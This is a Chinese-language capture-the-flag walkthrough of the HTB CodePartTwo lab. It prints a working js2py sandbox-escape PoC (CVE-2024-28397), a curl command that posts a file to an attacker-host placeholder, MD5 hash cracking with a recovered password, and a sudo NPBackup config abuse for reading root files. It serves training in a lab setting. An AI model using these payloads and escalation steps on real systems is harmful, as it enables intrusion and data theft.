# HTB CodePartTwo — 完整题解

> 本题复现 HTB CodePartTwo 的主要利用链。TryToPwn 在原题 User / Root 两个目标之外，额外增加了一个 Web 阶段 Flag，用于明确标记 js2py 沙箱逃逸后的 `app` 身份。Web Flag 是 TryToPwn 教学检查点，不是 HTB 原题 Flag。

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与服务

目标是 Ubuntu 20.04 Linux 主机。主要服务为：

- TCP/8000：Gunicorn 提供的 Flask 在线 JavaScript 编辑器。
- TCP/22：OpenSSH，供本地 Linux 用户登录。

先进行常规枚举：

```bash
nmap -sC -sV -p- <TARGET_IP>
```

首页提供注册、登录、在线编辑器以及源码 ZIP 下载。登录后可以运行 JavaScript、保存代码、加载已有代码和删除代码。源码下载是理解应用实现的重要入口。

本题的 Web 运行环境保留了真实的 `js2py==0.74`。该版本存在 CVE-2024-28397；调用 `js2py.disable_pyimport()` 并不能构成安全沙箱。不要把这个问题误认为 Flask 本身的漏洞。

<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## 阶段一：Web 执行身份（app）

### 1. 获取应用源码

下载首页提供的源码 ZIP：

```bash
curl -o app.zip http://<TARGET_IP>:8000/download
unzip app.zip -d app-source
```

查看 `app.py` 和 `requirements.txt`。重点关注：

- `/run_code` 将请求中的 JavaScript 直接交给 `js2py.eval_js()`。
- 依赖固定为 `js2py==0.74`。
- `/run_code` 没有检查登录 Session；它可以在未认证状态下调用。
- 其他代码管理操作需要登录，且保存代码按用户 ID 关联。

### 2. 利用 js2py 沙箱逃逸

CVE-2024-28397 可以从 JavaScript 对象访问 Python 对象层级，递归查找 `subprocess.Popen`，进而执行系统命令。下面是 PoC 的核心结构；将 `COMMAND` 替换为你希望以 Web 服务身份执行的命令：

```javascript
let hacked, bymarve, n11;
let getattr, obj;

hacked = Object.getOwnPropertyNames({});
bymarve = hacked.__getattribute__;
n11 = bymarve("__getattribute__");
obj = n11("__class__").__base__;
getattr = obj.__getattribute__;

function findpopen(o) {
    let result;
    for (let i in o.__subclasses__()) {
        let item = o.__subclasses__()[i];
        if (item.__module__ == "subprocess" && item.__name__ == "Popen") {
            return item;
        }
        if (item.__name__ != "type" && (result = findpopen(item))) {
            return result;
        }
    }
}

findpopen(obj)(COMMAND, -1, null, -1, -1, -1, null, null, true).communicate();
"done";
```

例如，在攻击机启动一个接收端，然后让目标执行：

```bash
curl -fsS -X POST --data-binary @/home/app/app/instance/web.txt http://<ATTACKER_IP>:9000/web
```

接收端需要能读取 HTTP POST 请求体。也可以先执行 `id`、`pwd` 等命令确认当前身份。该命令由 Flask/Gunicorn 的实际运行账户执行，身份为 `app`。

### 3. 获取 Web Flag

Web Flag 位于：

```text
/home/app/app/instance/web.txt
```

该文件由 root 拥有、属于 app 组，权限为 `0640`；`app` 可以正常读取。取得完整内容即完成 Web 阶段。

这枚 Flag 是 TryToPwn 增加的教学检查点，用于确认玩家已越过 JavaScript 执行环境边界并取得真实的 `app` 进程权限。

<!-- TTP-WRITEUP:STAGE:END web-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 阶段二：SQLite 凭据与 SSH（marco）

### 1. 枚举应用数据库

应用使用 SQLite。通过 Web 命令执行身份检查数据库：

```bash
sqlite3 /home/app/app/instance/users.db \
  'SELECT username, password_hash FROM user;'
```

可以看到本地用户账户的密码摘要。原题应用使用无盐 MD5 存储密码，因此可以将目标摘要复制到攻击机离线恢复。

Marco 的摘要：

```text
649c9d65a206a75f5abe509fe128bce5
```

### 2. 离线恢复密码

将摘要保存到文件，例如：

```text
marco:649c9d65a206a75f5abe509fe128bce5
```

使用 John the Ripper 和常见密码字典：

```bash
john --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt marco.hash
john --show --format=Raw-MD5 marco.hash
```

恢复出的密码为：

```text
sweetangelbabylove
```

### 3. SSH 登录并获取 User Flag

该凭据同时可用于 Linux 用户 `marco`：

```bash
ssh marco@<TARGET_IP>
```

登录后读取：

```bash
cat /home/marco/user.txt
```

该阶段验证的是从 Web 服务进程身份转移到独立 Linux 用户身份。User Flag 只允许 `marco` 读取。

<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 阶段三：NPBackup 配置与 root 保护数据

### 1. 枚举 sudo 权限

以 `marco` 身份检查：

```bash
sudo -l
```

允许无密码执行的程序是：

```text
/usr/local/bin/npbackup-cli
```

查看自己的配置文件：

```bash
ls -l /home/marco/npbackup.conf
cat /home/marco/npbackup.conf
```

配置文件由 `root:marco` 拥有，权限为 `0664`。因此 Marco 可以修改配置内容，而 sudo 运行的 NPBackup 进程会以 root 身份读取它。

### 2. 修改真实备份源

配置中默认仓库使用本地 Restic repository，原始备份源为应用目录。找到：

```yaml
repos:
  default:
    backup_opts:
      paths:
        - /home/app/app/
      source_type: folder_list
```

将备份路径改为：

```yaml
repos:
  default:
    backup_opts:
      paths:
        - /root
      source_type: folder_list
```

不要更改仓库 URI 或仓库密码。这里只改变 NPBackup 的真实备份源。

### 3. 创建新的备份快照

配置中的 `minimum_backup_age` 为 1440 分钟。使用 `--force` 强制执行备份：

```bash
sudo /usr/local/bin/npbackup-cli \
  -c /home/marco/npbackup.conf \
  --repo-name default \
  --backup --force
```

确认仓库中出现新的 Snapshot：

```bash
sudo /usr/local/bin/npbackup-cli \
  -c /home/marco/npbackup.conf \
  --repo-name default \
  --snapshots
```

### 4. 从快照读取 Root Flag

NPBackup 的 `--dump` 能从当前快照输出指定文件，不需要直接读取 root 文件系统，也不需要获得交互式 root Shell：

```bash
sudo /usr/local/bin/npbackup-cli \
  -c /home/marco/npbackup.conf \
  --repo-name default \
  --dump /root/root.txt
```

输出的完整内容就是 Root Flag。

这里考核的是：可写备份配置、root 权限运行的真实 NPBackup、可控备份源，以及从快照读取 root-only 文件的能力。最终目标是取得 root 保护的数据，不要求额外获得 root 登录 Shell。

<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 参考资料

- CVE-2024-28397 PoC 与分析：https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape
- NPBackup 3.0.1 源码：https://github.com/netinvent/npbackup/tree/v3.0.1
- Restic 0.17.3：https://github.com/restic/restic/tree/v0.17.3
- HTB CodePartTwo 官方页面：https://www.hackthebox.com/machines/codeparttwo
